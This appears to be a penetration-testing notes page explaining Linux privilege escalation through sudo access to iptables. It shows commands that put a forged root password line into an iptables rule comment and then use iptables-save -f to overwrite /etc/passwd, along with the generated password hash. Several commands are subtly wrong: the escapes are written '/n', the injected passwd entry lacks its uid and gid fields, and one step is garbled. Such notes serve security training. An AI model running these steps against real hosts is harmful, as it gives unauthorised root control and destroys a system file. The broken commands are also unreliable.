---
title: "Sudo iptables Abuse | Linux Privilege Escalation"
description: >-
  Sudo (iptables) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo iptables

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (iptables)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
<figure><img src="../../.gitbook/assets/{17667C7C-F156-4A91-BD54-F52F5758E629}.png" alt="" width="556"><figcaption></figcaption></figure>

#### Step 1: Comment rules via iptables <a href="#step-1-commenting-rules-via-iptables" id="step-1-commenting-rules-via-iptables"></a>

Take a simple example of a `iptables` command to add a firewall rule:

```bash
sudo iptables -A INPUT -i lo -j ACCEPT
```

> Comments (up to 256 characters) can be added to any rule using the `--comment` option. /
> Here is an example:

```bash
sudo iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'/nwhoami/n'
```

This works, and can be checked with the following command:

<figure><img src="../../.gitbook/assets/{D95DC442-7A25-4FBA-9454-BC6ED9264E14}.png" alt=""><figcaption></figcaption></figure>

#### Observation of potential vulnerability

With the `-f` option of the `iptables-save` command, it is possible to create files as root containing the content of the `iptables` rules. For example:

```bash
sudo /usr/sbin/iptables-save -f test
```

<figure><img src="../../.gitbook/assets/image (756).png" alt=""><figcaption></figcaption></figure>

The steps to exploit this vulnerability and gain privilege escalation are:

1. **Generate encrypted root password**/
   Use `openssl` to encrypt the new password in the appropriate format:

```bash
openssl passwd jordan1234
```

$1$l.gPAsBk$R9avz6cb3xAGhuCvecolm0

2. **Inject Password Change command**/
   Using the `--comment` option, inject the following command to change the root password

{% code overflow="wrap" %}
```bash
sudo /usr/sbin/iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'/nroot:$1$l.gPAsBk$R9avz6cb3xAGhuCvecolm0:root:/root:/bin/bash/n'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (757).png" alt=""><figcaption></figcaption></figure>

3. Crush `/etc/passwd`en running

```bash
sudo /usr/sbin/iptables-save -f /etc/passwd
```
